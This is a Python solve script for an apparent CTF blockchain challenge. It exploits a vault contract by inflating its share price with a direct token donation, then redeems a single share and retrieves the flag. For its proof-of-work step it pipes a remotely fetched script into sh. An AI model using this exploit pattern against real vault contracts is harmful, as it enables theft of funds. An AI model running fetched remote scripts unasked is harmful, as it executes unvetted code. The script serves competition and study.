#!/usr/bin/env python3
import argparse
import shlex
import subprocess
import sys

import requests
from eth_account import Account
from web3 import Web3


SETUP_ABI = [
    {
        "inputs": [],
        "name": "essence",
        "outputs": [{"internalType": "contract Essence", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "nexus",
        "outputs": [{"internalType": "contract CrystalNexus", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "conductRituals",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function",
    },
]

ESSENCE_ABI = [
    {
        "inputs": [{"internalType": "address", "name": "", "type": "address"}],
        "name": "balanceOf",
        "outputs": [{"internalType": "uint256", "name": "", "type": "uint256"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [
            {"internalType": "address", "name": "spender", "type": "address"},
            {"internalType": "uint256", "name": "amount", "type": "uint256"},
        ],
        "name": "approve",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "nonpayable",
        "type": "function",
    },
    {
        "inputs": [
            {"internalType": "address", "name": "to", "type": "address"},
            {"internalType": "uint256", "name": "amount", "type": "uint256"},
        ],
        "name": "transfer",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "nonpayable",
        "type": "function",
    },
]

NEXUS_ABI = [
    {
        "inputs": [{"internalType": "uint256", "name": "essenceAmount", "type": "uint256"}],
        "name": "attune",
        "outputs": [{"internalType": "uint256", "name": "crystals", "type": "uint256"}],
        "stateMutability": "nonpayable",
        "type": "function",
    },
    {
        "inputs": [
            {"internalType": "uint256", "name": "crystalAmount", "type": "uint256"},
            {"internalType": "address", "name": "recipient", "type": "address"},
        ],
        "name": "dissolve",
        "outputs": [{"internalType": "uint256", "name": "essenceOut", "type": "uint256"}],
        "stateMutability": "nonpayable",
        "type": "function",
    },
]


def solve_pow(base_url: str, session: requests.Session) -> None:
    challenge = session.get(f"{base_url}/challenge", timeout=15).json()["challenge"]
    cmd = f"curl -sSfL https://pwn.red/pow | sh -s {shlex.quote(challenge)}"
    solution = subprocess.check_output(cmd, shell=True, text=True).strip()
    res = session.post(f"{base_url}/solution", json={"solution": solution}, timeout=15)
    if res.status_code != 200:
        raise RuntimeError(f"PoW submit failed: {res.status_code} {res.text}")
    print("[+] PoW solved")


def send_tx(w3: Web3, acct: Account, tx: dict) -> None:
    signed = acct.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"tx failed: {tx_hash.hex()}")
    print(f"[+] tx: {tx_hash.hex()}")


def run(base_url: str) -> None:
    session = requests.Session()
    solve_pow(base_url, session)

    launch = session.post(f"{base_url}/launch", timeout=15).json()
    if not launch.get("success"):
        raise RuntimeError(f"launch failed: {launch}")

    rpc_url = launch["0"]["RPC_URL"].replace("{ORIGIN}", base_url)
    privkey = launch["1"]["PRIVKEY"]
    setup_addr = Web3.to_checksum_address(launch["2"]["SETUP_CONTRACT_ADDR"])
    wallet_addr = Web3.to_checksum_address(launch["3"]["WALLET_ADDR"])

    print(f"[+] RPC: {rpc_url}")
    print(f"[+] Setup: {setup_addr}")

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    if not w3.is_connected():
        raise RuntimeError("RPC connection failed")

    acct = Account.from_key(privkey)
    if acct.address.lower() != wallet_addr.lower():
        raise RuntimeError("private key does not match wallet address")

    setup = w3.eth.contract(address=setup_addr, abi=SETUP_ABI)
    essence_addr = Web3.to_checksum_address(setup.functions.essence().call())
    nexus_addr = Web3.to_checksum_address(setup.functions.nexus().call())

    essence = w3.eth.contract(address=essence_addr, abi=ESSENCE_ABI)
    nexus = w3.eth.contract(address=nexus_addr, abi=NEXUS_ABI)

    print(f"[+] Essence: {essence_addr}")
    print(f"[+] Nexus: {nexus_addr}")

    gas_price = w3.eth.gas_price
    nonce = w3.eth.get_transaction_count(acct.address)

    txs = [
        essence.functions.approve(nexus_addr, 1).build_transaction(
            {"from": acct.address, "nonce": nonce, "gas": 100000, "gasPrice": gas_price}
        ),
        nexus.functions.attune(1).build_transaction(
            {"from": acct.address, "nonce": nonce + 1, "gas": 200000, "gasPrice": gas_price}
        ),
        essence.functions.transfer(nexus_addr, 6000 * 10**18).build_transaction(
            {"from": acct.address, "nonce": nonce + 2, "gas": 100000, "gasPrice": gas_price}
        ),
        setup.functions.conductRituals().build_transaction(
            {"from": acct.address, "nonce": nonce + 3, "gas": 500000, "gasPrice": gas_price}
        ),
        nexus.functions.dissolve(1, acct.address).build_transaction(
            {"from": acct.address, "nonce": nonce + 4, "gas": 200000, "gasPrice": gas_price}
        ),
    ]

    for tx in txs:
        send_tx(w3, acct, tx)

    solved = setup.functions.isSolved().call()
    balance = essence.functions.balanceOf(acct.address).call()
    print(f"[+] player balance: {balance}")
    print(f"[+] isSolved: {solved}")

    flag_res = session.get(f"{base_url}/flag", timeout=15)
    print(f"[+] /flag: {flag_res.text}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Solve c2c2026-quals-blockchain-nexus")
    parser.add_argument(
        "--base-url",
        default="http://challenges.1pc.tf:50607",
        help="launcher base URL (example: http://challenges.1pc.tf:50607)",
    )
    args = parser.parse_args()

    try:
        run(args.base_url.rstrip("/"))
    except Exception as exc:
        print(f"[-] {exc}")
        sys.exit(1)
